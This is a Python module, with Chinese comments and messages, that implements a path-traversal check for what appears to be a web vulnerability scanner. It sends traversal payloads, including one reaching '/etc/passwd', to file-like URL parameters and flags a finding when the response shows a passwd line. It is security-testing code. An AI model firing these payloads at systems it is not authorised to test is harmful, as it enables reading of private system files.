"""路径穿越：文件类参数尝试读出 public 目录之外的内容。"""

from __future__ import annotations

from ..checks import CheckSpec
from ..models import FactCategory, FactStatus, Severity
from ..worker.tools import _fact, with_param

FILE_PARAM_HINTS = (
    "file",
    "filename",
    "filepath",
    "path",
    "doc",
    "download",
    "template",
    "page",
    "include",
    "src",
)

TRAVERSAL_PAYLOADS = (
    "../secret.txt",
    "..%2Fsecret.txt",
    "../../../../etc/passwd",
)
PASSWD_MARKER = "root:x:0"


def applies(param_name: str) -> bool:
    return param_name.lower() in FILE_PARAM_HINTS


async def run(ctx, url: str, name: str):
    for payload in TRAVERSAL_PAYLOADS:
        probe = with_param(url, name, payload)
        result = await ctx.request(
            "GET", probe, worker=ctx.worker_id, tag="traversal"
        )
        if not result.ok or PASSWD_MARKER not in result.text:
            continue
        detail = (
            f"向 {name} 参数传入 {payload} 后读取到了公开目录之外的文件内容"
            f"（含 {PASSWD_MARKER} 行），说明路径没有做规范化校验。"
        )
        return [
            _fact(
                ctx,
                FactCategory.FILE_TRUST,
                f"路径穿越: {name} 参数",
                detail,
                Severity.HIGH,
                FactStatus.VULNERABILITY,
                action=f"发送 {payload} 到 {name} 参数",
                target=probe,
                observed=f"响应 {result.status}，body 含 {PASSWD_MARKER} 行",
                request=f"GET {probe}",
                response=result.snippet(200),
            )
        ]
    return []


CHECK = CheckSpec(
    name="traversal",
    run=run,
    applies=applies,
    order=30,
    description="路径穿越（仅文件类参数）",
    rule_id="path_traversal",
    category="file_trust",
    severity="high",
    pack="injection",
    tags=("traversal", "lfi"),
    docs="文件类参数尝试读取 public 目录之外的内容",
    test="verify_coverage.py",
)
